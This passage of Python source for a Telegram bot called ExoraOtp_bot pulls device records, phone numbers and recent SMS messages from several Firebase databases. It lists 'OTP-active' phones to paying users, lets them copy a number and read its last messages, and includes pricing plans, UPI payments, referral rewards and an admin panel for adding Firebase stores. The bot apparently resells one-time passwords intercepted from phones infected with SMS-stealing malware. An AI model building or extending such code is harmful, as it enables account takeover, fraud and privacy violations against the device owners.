        fb_get_json(session, build_fb_endpoint(fb_url, "devices"), max_bytes=FB_CLIENTS_MAX_BYTES, retries=0),
    )
    cdict = cdata if (cst == "SUCCESS" and isinstance(cdata, dict) and cdata) else {}
    ddict = ddata if (dst == "SUCCESS" and isinstance(ddata, dict) and ddata) else {}
    if cdict and ddict:
        for cid, dinfo in ddict.items():
            if cid in cdict and isinstance(cdict[cid], dict) and isinstance(dinfo, dict):
                for k, v in dinfo.items():
                    cdict[cid].setdefault(k, v)
        return cdict, {}
    if cdict:
        return cdict, {}
    if ddict:
        return ddict, {}
    return {}, {}


async def _fetch_phone_lookup(session, fb_url: str, cid: str):
    try:
        murl = build_fb_endpoint(fb_url, f"messages/{cid}", query='orderBy="$key"&limitToLast=15')
        fetched, status, _ = await fb_get_json(
            session, murl, max_bytes=FB_CLIENTS_MAX_BYTES, timeout=min(FB_REQUEST_TIMEOUT, 4), retries=0
        )
        if status == "SUCCESS" and isinstance(fetched, dict):
            return cid, extract_phone_from_messages(fetched)
    except Exception:
        pass
    return cid, None


async def fetch_devices_from_one(fb_url: str, fb_tag: str, only_online: bool = True, prefetched=None) -> Dict[str, dict]:
    session = aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=FB_REQUEST_TIMEOUT))
    result = {}
    try:
        clients, messages_node = prefetched or await _try_fetch_clients(session, fb_url)
        if not clients:
            return {}
        phone_lookups = {}
        lookup_ids = [
            str(cid) for cid, info in clients.items()
            if isinstance(info, dict)
            and (not only_online or info.get("status") is True)
            and not _get_mob_no(info)
            and not isinstance(messages_node.get(cid), dict)
        ][:50]
        if lookup_ids:
            lookup_results = await asyncio.gather(*[
                _fetch_phone_lookup(session, fb_url, cid) for cid in lookup_ids
            ], return_exceptions=True)
            phone_lookups = {
                cid: phone for res in lookup_results
                if isinstance(res, tuple)
                for cid, phone in [res]
                if phone
            }
        for cid, info in clients.items():
            try:
                if not isinstance(info, dict):
                    continue
                is_online = info.get("status") is True
                if only_online and not is_online:
                    continue
                if not only_online and is_online:
                    continue
                phone = _get_mob_no(info)
                if not phone:
                    m_data = messages_node.get(cid) if isinstance(messages_node, dict) else None
                    if not isinstance(m_data, dict):
                        try:
                            ext = phone_lookups.get(str(cid))
                            if ext:
                                phone = ext
                        except Exception:
                            pass
                    if isinstance(m_data, dict) and m_data:
                        ext = extract_phone_from_messages(m_data)
                        if ext:
                            phone = ext
                # STRICT: Only devices with valid 10-digit phone number (no hex IDs!)
                if not phone or not _is_valid_phone(phone):
                    continue
                prefixed_id = f"{fb_tag}|{cid}"
                result[prefixed_id] = {
                    "name": _get_device_name(info, cid),
                    "phone": phone,
                    "raw": info,
                    "online": is_online,
                    "fb_url": fb_url,
                    "fb_tag": fb_tag,
                    "real_cid": cid,
                }
            except Exception:
                continue
        return result
    finally:
        try:
            await session.close()
        except Exception:
            pass


async def fetch_counts_from_one(fb_url: str, fb_tag: str, prefetched=None) -> Tuple[int, int]:
    session = aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=FB_REQUEST_TIMEOUT))
    online = offline = 0
    try:
        clients, _ = prefetched or await _try_fetch_clients(session, fb_url)
        if not clients:
            return 0, 0
        for cid, info in clients.items():
            try:
                if not isinstance(info, dict):
                    continue
                if info.get("status") is True:
                    online += 1
                else:
                    offline += 1
            except Exception:
                continue
        return online, offline
    finally:
        try:
            await session.close()
        except Exception:
            pass


async def fetch_counts_all_firebases(fb_list: List[tuple], prefetched=None) -> Tuple[int, int, Dict[str, dict]]:
    prefetched = prefetched or {}
    tasks = [fetch_counts_from_one(url, tag, prefetched=prefetched.get(url)) for url, tag in fb_list]
    results = await asyncio.gather(*tasks, return_exceptions=True)
    total_online = total_offline = 0
    per_fb: Dict[str, dict] = {}
    for (url, tag), r in zip(fb_list, results):
        if isinstance(r, Exception) or not r:
            per_fb[tag] = {"online": 0, "offline": 0}
            continue
        per_fb[tag] = {"online": r[0], "offline": r[1]}
        total_online += r[0]
        total_offline += r[1]
    return total_online, total_offline, per_fb


async def fetch_devices_all_firebases(fb_list: List[tuple], only_online: bool = True, max_per_fb: int = 100, prefetched=None) -> Dict[str, dict]:
    prefetched = prefetched or {}
    tasks = [fetch_devices_from_one(url, tag, only_online, prefetched=prefetched.get(url)) for url, tag in fb_list]
    results = await asyncio.gather(*tasks, return_exceptions=True)
    merged = {}
    for r in results:
        if isinstance(r, Exception) or not r:
            continue
        for k, v in list(r.items())[:max_per_fb]:
            merged[k] = v
    return merged


async def refresh_global_device_cache():
    global global_device_cache, _last_refresh_time
    if not global_fb_list:
        global_device_cache = {
            "devices": {}, "online_count": 0, "offline_count": 0,
            "per_fb": {}, "updated_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
        }
        _save_global_device_cache(global_device_cache)
        _last_refresh_time = time.monotonic()
        return global_device_cache
    try:
        devices_task = fetch_devices_all_firebases(global_fb_list, only_online=True, max_per_fb=150)
        counts_task = fetch_counts_all_firebases(global_fb_list)
        devices, (online_count, offline_count, per_fb) = await asyncio.gather(devices_task, counts_task)
        global_device_cache = {
            "devices": devices or {},
            "online_count": len(devices or {}),
            "raw_online_count": online_count,
            "offline_count": offline_count,
            "per_fb": per_fb or {},
            "updated_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
        }
        _save_global_device_cache(global_device_cache)
        _last_refresh_time = time.monotonic()
    except Exception as exc:
        logger.error("global device cache refresh failed: %s", exc)
    return global_device_cache


async def _global_device_refresh_loop():
    global _last_refresh_time
    while True:
        try:
            await refresh_global_device_cache()
            _last_refresh_time = time.monotonic()
            await asyncio.sleep(ADMIN_DEVICE_REFRESH_INTERVAL)
        except asyncio.CancelledError:
            raise
        except Exception as exc:
            logger.error("global device refresh loop: %s", exc)
            await asyncio.sleep(ADMIN_DEVICE_REFRESH_INTERVAL)


async def fetch_last_sms(fb_url: str, device_id: str, limit: int = FB_MESSAGES_LIMIT):
    session = aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=FB_REQUEST_TIMEOUT))
    try:
        url = build_fb_endpoint(fb_url, f"messages/{device_id}", query=f'orderBy="$key"&limitToLast={limit}')
        data, status, _ = await fb_get_json(session, url)
        if status == "SUCCESS" and isinstance(data, (dict, list)):
            return _newest_with_keys(data, limit=limit)
        url = build_fb_endpoint(fb_url, f"messages/{device_id}")
        data, status, _ = await fb_get_json(session, url)
        if status != "SUCCESS" or not isinstance(data, (dict, list)):
            return []
        return _newest_with_keys(data, limit=limit)
    finally:
        try:
            await session.close()
        except Exception:
            pass


# ============================================================
# SESSION STORE
# ============================================================
user_sessions: Dict[int, dict] = {}
sms_monitor_tasks: Dict[int, asyncio.Task] = {}
sms_monitor_state: Dict[int, dict] = {}
admin_panel_live_tasks: Dict[int, asyncio.Task] = {}
BOT_USERNAME: str = "ExoraOtp_bot"


# ============================================================
# FORCE JOIN HELPERS
# ============================================================
def _is_member_status(status: str) -> bool:
    return status in {"member", "administrator", "creator"}


async def get_unjoined_channels(bot, user_id: int) -> List[dict]:
    unjoined = []
    if user_id in ADMIN_IDS:
        return unjoined
    for channel in REQUIRED_CHANNELS:
        try:
            member = await bot.get_chat_member(chat_id=channel["id"], user_id=user_id)
            if not _is_member_status(member.status):
                unjoined.append(channel)
        except Exception:
            unjoined.append(channel)
    return unjoined


async def check_force_join(bot, user_id: int) -> bool:
    if user_id in ADMIN_IDS:
        return True
    if not REQUIRED_CHANNELS:
        return True
    for channel in REQUIRED_CHANNELS:
        try:
            member = await bot.get_chat_member(chat_id=channel["id"], user_id=user_id)
            if not _is_member_status(member.status):
                return False
        except Exception:
            return False
    return True


def build_dynamic_force_join_keyboard(unjoined_channels: List[dict]) -> InlineKeyboardMarkup:
    rows = []
    styles = ["danger", "primary", "danger", "primary"]
    for i, c in enumerate(unjoined_channels):
        style = styles[i % len(styles)]
        try:
            btn = InlineKeyboardButton(
                text=f"𝗝𝗢𝗜𝗡 {c.get('label','CHANNEL')[:25]}",
                url=c["url"],
                api_kwargs={"style": style},
            )
        except TypeError:
            btn = InlineKeyboardButton(text=f"𝗝𝗢𝗜𝗡 {c.get('label','CHANNEL')[:25]}", url=c["url"])
        rows.append([btn])
    try:
        check_btn = InlineKeyboardButton(
            text="✅ 𝗖𝗛𝗘𝗖𝗞 𝗠𝗘𝗠𝗕𝗘𝗥𝗦𝗛𝗜𝗣",
            callback_data="force_verify",
            api_kwargs={"style": "success"},
        )
    except TypeError:
        check_btn = InlineKeyboardButton(text="✅ 𝗖𝗛𝗘𝗖𝗞 𝗠𝗘𝗠𝗕𝗘𝗥𝗦𝗛𝗜𝗣", callback_data="force_verify")
    rows.append([check_btn])
    return InlineKeyboardMarkup(rows)


def build_forcejoin_caption(first_name: str = "User") -> str:
    return (
        f"📡 𝐂𝐇𝐀𝐍𝐍𝐄𝐋 𝐉𝐎𝐈𝐍 𝐑𝐄𝐐𝐔𝐈𝐑𝐄𝐃\n\n"
        f"👋 Hello, {first_name}!\n\n"
        "Join all channels below, then tap\n"
        "✅ 𝐂𝐇𝐄𝐂𝐊 𝐌𝐄𝐌𝐁𝐄𝐑𝐒𝐇𝐈𝐏."
    )


def build_welcome_caption_joined(first_name: str, user_id: int) -> str:
    safe_name = (first_name or "User").strip()
    refer_link = f"https://t.me/{BOT_USERNAME}?start=ref_{user_id}"
    remaining = "Permanent ♾️" if user_id in ADMIN_IDS else format_remaining_time(user_id)
    rec = _ensure_user_record(user_id, is_new_user=False)
    ref_count = rec.get("referral_count", 0)
    status = "Active" if has_access(user_id) else "Expired"
    online_count = len(global_device_cache.get("devices") or {})
    updated_at = global_device_cache.get("updated_at") or "Loading..."
    return (
        f"╭━━━━━━━━━━━━━━━━━━━━━━╮\n"
        f"🤖 𝗘𝗫𝗢𝗥𝗔 𝗢𝗧𝗣 𝗕𝗢𝗧\n"
        f"╰━━━━━━━━━━━━━━━━━━━━━━╯\n\n"
        f"👋 𝗪𝗲𝗹𝗰𝗼𝗺𝗲, {safe_name}!\n\n"
        f"╭──────────────────────╮\n"
        f"⏱️ 𝗔𝗖𝗖𝗘𝗦𝗦 › {remaining}\n"
        f"🟢 𝗦𝗧𝗔𝗧𝗨𝗦 › ✅ {status}\n"
        f"╰──────────────────────╯\n\n"
        f"╭━━━ 📡 𝗟𝗜𝗩𝗘 𝗦𝗧𝗔𝗧𝗦 ━━━╮\n"
        f"🟢 𝗢𝗻𝗹𝗶𝗻𝗲 𝗱𝗲𝘃𝗶𝗰𝗲𝘀 › {online_count}\n"
        f"🔑 𝗢𝗧𝗣-𝗮𝗰𝘁𝗶𝘃𝗲 › {online_count}\n"
        f"╰━━━━━━━━━━━━━━━━━━━━━━╯\n\n"
        f"🕐 𝗟𝗮𝘀𝘁 𝗦𝘆𝗻𝗰 › {updated_at}\n"
        f"🔄 𝗔𝘂𝘁𝗼 𝗥𝗲𝗳𝗿𝗲𝘀𝗵 › 𝟭𝟴𝟬𝘀\n\n"
        f"👥 𝗥𝗲𝗳𝗲𝗿𝗿𝗮𝗹𝘀 › {ref_count}\n"
        f"🔗 {refer_link}\n\n"
        f"🎁 𝟭 𝗿𝗲𝗳𝗲𝗿 = 𝟭 𝗛𝗢𝗨𝗥 𝗮𝗰𝗰𝗲𝘀𝘀\n\n"
        f"👇 𝗧𝗮𝗽 𝗯𝗲𝗹𝗼𝘄 𝘁𝗼 𝘀𝘁𝗮𝗿𝘁"
    )


# ============================================================
# STYLING HELPERS
# ============================================================
def _bold_blockquote(text: str) -> str:
    if str(text).lstrip().startswith("<blockquote>"):
        return str(text)
    raw = str(text)
    def convert_plain(value: str) -> str:
        converted = []
        for char in value.replace("*", ""):
            code = ord(char)
            if "A" <= char <= "Z":
                converted.append(chr(0x1D5D4 + (code - ord("A"))))
            elif "a" <= char <= "z":
                converted.append(chr(0x1D5EE + (code - ord("a"))))
            elif "0" <= char <= "9":
                converted.append(chr(0x1D7EC + (code - ord("0"))))
            else:
                converted.append(char)
        return html_escape("".join(converted), quote=False)
    pieces = []
    cursor = 0
    pattern = re.compile(
        r"(?P<html_code><code>(?P<html_inner>.*?)</code>)|(?P<bt>`(?P<bt_inner>[^`]+)`)",
        re.DOTALL | re.IGNORECASE,
    )
    for match in pattern.finditer(raw):
        pieces.append(convert_plain(raw[cursor:match.start()]))
        if match.group("html_code"):
            pieces.append(f"<code>{html_escape(match.group('html_inner'), quote=False)}</code>")
        else:
            pieces.append(f"<code>{html_escape(match.group('bt_inner'), quote=False)}</code>")
        cursor = match.end()
    pieces.append(convert_plain(raw[cursor:]))
    return f"<blockquote>{''.join(pieces)}</blockquote>"


def styled_button(text: str, callback_data: str, style: str = None, icon_custom_emoji_id: str = None):
    kwargs = {"callback_data": callback_data}
    if style:
        kwargs["api_kwargs"] = {"style": style}
        if icon_custom_emoji_id:
            kwargs["api_kwargs"]["icon_custom_emoji_id"] = icon_custom_emoji_id
    try:
        return InlineKeyboardButton(text, **kwargs)
    except TypeError:
        return InlineKeyboardButton(text, callback_data=callback_data)


def copy_button(text: str, copy_value: str, style: str = "primary"):
    val = str(copy_value or "")
    payload = {"copy_text": {"text": val}}
    if style:
        payload["style"] = style
    try:
        return InlineKeyboardButton(text, api_kwargs=payload)
    except TypeError:
        try:
            return InlineKeyboardButton(text, copy_text={"text": val})
        except TypeError:
            return InlineKeyboardButton(text, callback_data=f"copynum:{val}")


def _esc(val) -> str:
    return html_escape(str(val if val is not None else "—"), quote=False)


def _format_time(ts_key) -> str:
    if not ts_key:
        return "Unknown"
    try:
        s = str(ts_key).strip()
        if re.fullmatch(r"\d+", s):
            n = int(s)
            if n > 10**12:
                n //= 1000
            elif n < 10**9:
                return s
            return datetime.fromtimestamp(n).strftime("%d-%m-%Y | %I:%M:%S %p")
        return s
    except Exception:
        return str(ts_key)


# ============================================================
# SEND WELCOME
# ============================================================
async def send_welcome_text(chat_id: int, first_name: str, *, user_id: int = 0, show_force_join: bool, reply_markup=None, bot=None):
    try:
        caption = build_forcejoin_caption(first_name) if show_force_join else build_welcome_caption_joined(first_name, user_id)
        if bot is None:
            return
        await bot.send_message(chat_id=chat_id, text=_bold_blockquote(caption), parse_mode="HTML", reply_markup=reply_markup)
    except Exception as e:
        logger.error(f"[WELCOME] error: {e}")


# ============================================================
# ACCESS MIDDLEWARE (SPAM FIXED)
# ============================================================
async def _require_access(update: Update, context: ContextTypes.DEFAULT_TYPE, *, edit_target=None):
    user = update.effective_user
    uid = user.id

    if maintenance_mode and uid not in ADMIN_IDS:
        maintenance_text = _bold_blockquote("🛠️ 𝗕𝗢𝗧 𝗠𝗔𝗜𝗡𝗧𝗘𝗡𝗔𝗡𝗖𝗘 𝗠𝗢𝗗𝗘 𝗢𝗡 ⚙️")
        if update.callback_query:
            q = update.callback_query
            try:
                if getattr(q.message, "photo", None):
                    await q.edit_message_caption(caption=maintenance_text, parse_mode="HTML")
                else:
                    await q.edit_message_text(text=maintenance_text, parse_mode="HTML")
            except Exception:
                pass
        elif update.effective_message:
            try:
                await update.effective_message.reply_text(maintenance_text, parse_mode="HTML")
            except Exception:
                pass
        return False

    if REQUIRED_CHANNELS and uid not in ADMIN_IDS:
        joined = await check_force_join(context.bot, uid)
        user_access_state[uid] = joined
        if not joined:
            unjoined = await get_unjoined_channels(context.bot, uid)
            kb = build_dynamic_force_join_keyboard(unjoined)
            caption = build_forcejoin_caption(user.first_name or "User")
            if update.callback_query:
                q = update.callback_query
                try:
                    if getattr(q.message, "photo", None):
                        await q.edit_message_caption(caption=_bold_blockquote(caption), parse_mode="HTML", reply_markup=kb)
                    else:
                        await q.edit_message_text(text=_bold_blockquote(caption), parse_mode="HTML", reply_markup=kb)
                except Exception:
                    try:
                        await q.answer("⚠️ Join channels first!", show_alert=True)
                    except Exception:
                        pass
                return False
            chat_id = update.effective_chat.id if update.effective_chat else update.callback_query.message.chat_id
            await send_welcome_text(chat_id=chat_id, first_name=user.first_name or "User", user_id=uid, show_force_join=True, reply_markup=kb, bot=context.bot)
            return False

    if uid not in ADMIN_IDS and not has_access(uid):
        if claim_new_user_trial(uid):
            chat_id = update.effective_chat.id if update.effective_chat else update.callback_query.message.chat_id
            await context.bot.send_message(
                chat_id=chat_id,
                text=_bold_blockquote(
                    "🎁 𝐅𝐑𝐄𝐄 𝐓𝐑𝐈𝐀𝐋 𝐀𝐂𝐓𝐈𝐕𝐀𝐓𝐄𝐃\n\n"
                    f"⏳ {NEW_USER_TRIAL_MINUTES} 𝐌𝐢𝐧𝐮𝐭𝐞𝐬 𝐅𝐫𝐞𝐞 𝐀𝐜𝐜𝐞𝐬𝐬\n\n"
                    "✅ Enjoy the bot!"
                ),
                parse_mode="HTML",
            )
            return True

        access_msg = _bold_blockquote(
            "⚠️ 𝗔𝗖𝗖𝗘𝗦𝗦 𝗥𝗘𝗦𝗧𝗥𝗜𝗖𝗧𝗘𝗗\n\n"
            "🔒 𝗬𝗼𝘂𝗿 𝗮𝗰𝗰𝗲𝘀𝘀 𝗵𝗮𝘀 𝗲𝘅𝗽𝗶𝗿𝗲𝗱.\n\n"
            f"🎁 𝟭 𝗥𝗘𝗙𝗘𝗥 = {format_duration_seconds(REFERRAL_SECONDS)} 𝗔𝗖𝗖𝗘𝗦𝗦\n\n"
            "🔗 𝗬𝗢𝗨𝗥 𝗥𝗘𝗙𝗘𝗥𝗥𝗔𝗟 𝗟𝗜𝗡𝗞 :\n"
            f"<code>https://t.me/{BOT_USERNAME}?start=ref_{uid}</code>\n\n"
            "📌 𝗦𝗵𝗮𝗿𝗲 𝘁𝗵𝗶𝘀 𝗹𝗶𝗻𝗸 𝘄𝗶𝘁𝗵 𝗳𝗿𝗶𝗲𝗻𝗱𝘀 𝘁𝗼 𝗴𝗲𝘁 𝗮𝗰𝗰𝗲𝘀𝘀!"
        )
        exp_kb = InlineKeyboardMarkup([[
            styled_button("🛒 𝗕𝗨𝗬 𝗔𝗖𝗖𝗘𝗦𝗦", "buy_access", "success"),
            styled_button("💎 𝗥𝗘𝗙𝗘𝗥𝗥𝗔𝗟", "refer_earn", "primary"),
        ]])
        if update.callback_query:
            q = update.callback_query
            try:
                if getattr(q.message, "photo", None):
                    await q.edit_message_caption(caption=access_msg, parse_mode="HTML", reply_markup=exp_kb)
                else:
                    await q.edit_message_text(text=access_msg, parse_mode="HTML", reply_markup=exp_kb)
            except Exception as e:
                if "message is not modified" not in str(e).lower():
                    last = context.user_data.get("last_exp_alert", 0)
                    if time.time() - last > 3:
                        context.user_data["last_exp_alert"] = time.time()
                        try:
                            await q.answer("⚠️ Access Expired! Buy access or refer.", show_alert=True)
                        except Exception:
                            pass
            return False
        if update.effective_message:
            try:
                await update.effective_message.reply_text(access_msg, parse_mode="HTML", reply_markup=exp_kb)
            except Exception:
                pass
        return False
    return True


# ============================================================
# FORCE VERIFY
# ============================================================
async def force_verify_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    uid = q.from_user.id
    first_name = q.from_user.first_name or "User"
    if maintenance_mode and uid not in ADMIN_IDS:
        try:
            await q.edit_message_text(text=_bold_blockquote("🛠️ 𝗠𝗔𝗜𝗡𝗧𝗘𝗡𝗔𝗡𝗖𝗘 𝗠𝗢𝗗𝗘 𝗢𝗡"), parse_mode="HTML")
        except Exception:
            pass
        return
    joined = await check_force_join(context.bot, uid)
    user_access_state[uid] = joined
    if joined:
        try:
            await q.answer("✅ All channels joined!")
        except Exception:
            pass
        try:
            await q.message.delete()
        except Exception:
            pass
        if not await _require_access(update, context):
            return
        await _send_main_menu(context, q.message.chat_id, first_name, uid)
    else:
        unjoined = await get_unjoined_channels(context.bot, uid)
        try:
            await q.answer("❌ Join all channels first!", show_alert=True)
        except Exception:
            pass
        kb = build_dynamic_force_join_keyboard(unjoined)
        try:
            await q.edit_message_text(text=_bold_blockquote(build_forcejoin_caption(first_name)), parse_mode="HTML", reply_markup=kb)
        except Exception:
            pass


# ============================================================
# MAIN MENU
# ============================================================
def connect_inline_kb(uid: Optional[int] = None):
    rows = [
        [
            styled_button("📱 𝗚𝗘𝗧 𝗡𝗨𝗠𝗕𝗘𝗥", "get_number", "success"),
            styled_button("🛒 𝗕𝗨𝗬 𝗔𝗖𝗖𝗘𝗦𝗦", "buy_access", "success"),
        ],
        [
            styled_button("💎 𝗥𝗘𝗙𝗘𝗥 & 𝗘𝗔𝗥𝗡", "refer_earn", "primary"),
            styled_button("👤 𝗣𝗥𝗢𝗙𝗜𝗟𝗘", "profile", "primary"),
        ],
    ]
    if uid is not None and uid in ADMIN_IDS:
        rows.append([styled_button("👑 𝗔𝗗𝗠𝗜𝗡 𝗣𝗔𝗡𝗘𝗟", "admin_panel", "danger")])
    return InlineKeyboardMarkup(rows)


async def _send_main_menu(context, chat_id: int, first_name: str, uid: int):
    await send_welcome_text(chat_id=chat_id, first_name=first_name, user_id=uid, show_force_join=False, reply_markup=connect_inline_kb(uid), bot=context.bot)


# ============================================================
# ADMIN KEYBOARDS
# ============================================================
def admin_panel_kb():
    maint_label = "🟢 TURN BOT ON" if maintenance_mode else "🔴 MAINTENANCE ON"
    return InlineKeyboardMarkup([
        [styled_button("🔥 FIREBASE DBS", "admin_manage_fb", "primary"), styled_button("👥 USERS", "admin_users", "primary")],
        [styled_button("💰 PRICING PLANS", "admin_pricing", "success"), styled_button("📢 BROADCAST", "admin_broadcast", "success")],
        [styled_button("💳 SET UPI", "admin_set_upi", "success"), styled_button("📸 SET QR", "admin_set_qr", "success")],
        [styled_button("📢 OTP GROUP", "admin_otp_group", "primary"), styled_button("🔗 CHANNELS", "admin_channels", "primary")],
        [styled_button(maint_label, "admin_toggle_maintenance", "danger"), styled_button("🎁 GIFT ACCESS", "admin_gift_access", "success")],
        [styled_button("➕ ADD FIREBASE", "admin_add_firebase", "success"), styled_button("📊 STATS", "admin_stats", "primary")],
        [styled_button("🏠 MENU", "menu_back", "danger")],
    ])


def admin_gift_kb():
    return InlineKeyboardMarkup([
        [styled_button("👤 GIFT SINGLE USER", "admin_gift_single", "primary")],
        [styled_button("👥 GIFT ALL USERS", "admin_gift_all", "success")],
        [styled_button("🔙 ADMIN PANEL", "admin_back", "danger")],
    ])


def admin_pricing_kb():
    plans = _get_pricing_plans()
    rows = []
    for i, p in enumerate(plans):
        rows.append([styled_button(f"🗑 {_plan_label(p)}", f"admin_del_plan:{i}", "danger")])
    rows.append([styled_button("➕ ADD PLAN", "admin_add_plan", "success")])
    rows.append([styled_button("🔙 ADMIN PANEL", "admin_back", "danger")])
    return InlineKeyboardMarkup(rows)


def _build_pricing_text() -> str:
    plans = _get_pricing_plans()
    if not plans:
        return "💰 <b>PRICING PLANS</b>\n\nAbhi koi plan set nahi hai.\n➕ ADD PLAN dabakar plan add karein."
    lines = ["💰 <b>PRICING PLANS</b>\n"]
    for i, p in enumerate(plans, 1):
        lines.append(f"{i}. {_esc(_plan_label(p))}")
    lines.append("\n➕ ADD PLAN se naya plan add karein.\n🗑 se delete karein.")
    return "\n".join(lines)


def admin_firebases_kb():
    rows = []
    if not global_fb_list:
        rows.append([styled_button("➕ ADD FIREBASE", "admin_add_firebase", "success")])
    else:
        for i, (url, tag) in enumerate(global_fb_list):
            rows.append([
                styled_button(f"🔥 {tag}", f"admin_fb_info:{i}", "primary"),
                styled_button("🔄 REFRESH", f"admin_fb_refresh:{i}", "success"),
            ])
            rows.append([styled_button("🗑 DELETE", f"admin_fb_delete:{i}", "danger")])
        if len(global_fb_list) < MAX_FIREBASES:
            rows.append([styled_button("➕ ADD FIREBASE", "admin_add_firebase", "success")])
    rows.append([styled_button("🔙 ADMIN PANEL", "admin_back", "danger")])
    return InlineKeyboardMarkup(rows)


def admin_back_kb():
    return InlineKeyboardMarkup([[styled_button("🔙 ADMIN PANEL", "admin_back", "danger")]])


def admin_channels_kb():
    rows = []
    for index, channel in enumerate(REQUIRED_CHANNELS):
        rows.append([styled_button(
            f"🗑 REMOVE {channel.get('label', channel.get('id', '?'))[:30]}",
            f"admin_remove_channel:{index}", "danger"
        )])
    rows.append([styled_button("➕ ADD CHANNEL", "admin_add_channel", "success")])
    rows.append([styled_button("🔙 ADMIN PANEL", "admin_back", "primary")])
    return InlineKeyboardMarkup(rows)


# ============================================================
# DEVICE LIST (DEDUPED + ONLY VALID 10-DIGIT NUMBERS)
# ============================================================
DEVICES_PER_PAGE = 8


def _dedupe_devices(devices: Dict[str, dict]) -> List[Tuple[str, dict]]:
    seen = set()
    out = []
    for cid, info in devices.items():
        if not isinstance(info, dict):
            continue
        phone = str(info.get("phone") or "").strip()
        if not (phone and _is_valid_phone(phone)):
            continue  # Skip devices without valid 10-digit phone (no hex IDs!)
        if phone in seen:
            continue
        seen.add(phone)
        out.append((cid, info))
    return out


def device_list_kb(devices: Dict[str, dict], mode: str = "online", page: int = 0):
    items = _dedupe_devices(devices)[:200]
    total_pages = max(1, (len(items) + DEVICES_PER_PAGE - 1) // DEVICES_PER_PAGE)
    page = max(0, min(page, total_pages - 1))
    start = page * DEVICES_PER_PAGE
    page_items = items[start:start + DEVICES_PER_PAGE]
    rows = []
    row_buf = []
    for cid, info in page_items:
        phone = str(info.get("phone") or "").strip()
        row_buf.append(styled_button(f"⚡ {phone}"[:30], f"dev:{cid}", "success"))
        if len(row_buf) == 2:
            rows.append(row_buf)
            row_buf = []
    if row_buf:
        rows.append(row_buf)
    nav = []
    if page > 0:
        nav.append(styled_button("◀️ PREV", f"devpage:{page-1}", "primary"))
    nav.append(styled_button(f"📄 {page+1}/{total_pages}", "noop", "primary"))
    if page < total_pages - 1:
        nav.append(styled_button("NEXT ▶️", f"devpage:{page+1}", "primary"))
    rows.append(nav)
    rows.append([styled_button("🔄 REFRESH", "get_number", "primary")])
    rows.append([styled_button("🔙 BACK TO MAIN MENU", "menu_back", "danger")])
    return InlineKeyboardMarkup(rows)


def device_actions_kb(device_id: str, phone: str = "", mode: str = "online"):
    copy_val = phone or _parse_prefixed(device_id)[1]
    return InlineKeyboardMarkup([
        [copy_button("📋 COPY NUMBER", copy_val, "primary")],
        [
            styled_button("📩 LAST 5 SMS", f"sms:{device_id}", "primary"),
            styled_button("📱 CHANGE NUMBER", "get_number", "success"),
        ],
        [styled_button("🔙 BACK TO DEVICE LIST", "get_number", "danger")],
    ])


def sms_view_kb(device_id: str, mode: str = "online"):
    return InlineKeyboardMarkup([
        [styled_button("🔄 REFRESH", f"sms_refresh:{device_id}", "primary")],
        [styled_button("📱 CHANGE NUMBER", "get_number", "success")],
        [styled_button("🔙 BACK TO DEVICE", f"dev:{device_id}", "danger")],
    ])


# ============================================================
# ADMIN PANEL LIVE
# ============================================================
def _seconds_until_next_refresh() -> int:
    return max(0, int(ADMIN_DEVICE_REFRESH_INTERVAL - (time.monotonic() - _last_refresh_time)))


def _build_admin_fb_text() -> str:
    if not global_fb_list:
        return "<b>📋 Manage Firebases</b>\n\nAbhi koi Firebase add nahi hai.\n➕ ADD FIREBASE se URL add karo."
    lines = ["<b>📋 Manage Firebases</b>\n"]
    per_fb = global_device_cache.get("per_fb", {}) or {}
    for url, tag in global_fb_list:
        counts = per_fb.get(tag) or {}
        online = int(counts.get("online", 0))
        offline = int(counts.get("offline", 0))
        lines.append(f"<b>{_esc(tag)}</b>\n   🟢 {online}  |  🔴 {offline}  |  📊 {online + offline}")
    lines.append(f"\nTotal panels: {len(global_fb_list)}/{MAX_FIREBASES}")
    lines.append(f"Cache: <code>{_esc(global_device_cache.get('updated_at') or 'not loaded')}</code>")
    rem = _seconds_until_next_refresh()
    mins, secs = divmod(rem, 60)
    lines.append(f"\n⏳ Next auto-refresh in: <b>{mins}:{secs:02d}</b>")
    lines.append("🔄 REFRESH to update now.")
    return "\n".join(lines)


async def _admin_panel_live_loop(bot, uid: int, chat_id: int, message_id: int):
    last_rendered = ""
    try:
        while True:
            await asyncio.sleep(ADMIN_PANEL_EDIT_INTERVAL)
            if uid not in admin_panel_live_tasks:
                break
            text = _build_admin_fb_text()
            if text == last_rendered:
                continue
            try:
                await bot.edit_message_text(chat_id=chat_id, message_id=message_id, text=text, parse_mode="HTML", reply_markup=admin_firebases_kb())
                last_rendered = text
            except Exception as exc:
                msg = str(exc).lower()
                if "message is not modified" in msg:
                    last_rendered = text
                    continue
                if "message to edit not found" in msg or "message can't be edited" in msg:
                    break
    except asyncio.CancelledError:
        raise
    finally:
        admin_panel_live_tasks.pop(uid, None)


def _stop_admin_panel_live_task(uid: int):
    task = admin_panel_live_tasks.pop(uid, None)
    if task and not task.done():
        task.cancel()


async def _start_admin_panel_live_task(bot, uid: int, chat_id: int, message_id: int):
    _stop_admin_panel_live_task(uid)
    admin_panel_live_tasks[uid] = asyncio.create_task(_admin_panel_live_loop(bot, uid, chat_id, message_id))


# ============================================================
# SESSION & EDIT HELPERS
# ============================================================
async def _ensure_session(uid: int):
    sess = user_sessions.get(uid)
    if not sess:
        sess = {"fb_list": [], "devices": {}, "current_device": "", "mode": "online", "device_page": 0}
        user_sessions[uid] = sess
    return sess


async def _safe_edit_callback_message(q, text: str, *, parse_mode=None, reply_markup=None):
    msg = q.message
    is_photo = bool(getattr(msg, "photo", None))
    try:
        if is_photo:
            await q.edit_message_caption(caption=text, parse_mode=parse_mode, reply_markup=reply_markup)
        else:
            await q.edit_message_text(text, parse_mode=parse_mode, reply_markup=reply_markup)
        return True
    except Exception as e1:
        if "message is not modified" in str(e1).lower():
            return True
        try:
            await q.bot.send_message(chat_id=msg.chat_id, text=text, parse_mode=parse_mode, reply_markup=reply_markup)
            return True
        except Exception as e2:
            logger.error("fallback send_message failed: %s", e2)
            return False


async def _show_cached_device_list(q, sess):
    devices = sess.get("devices", {})
    page = int(sess.get("device_page", 0) or 0)
    unique_items = _dedupe_devices(devices)
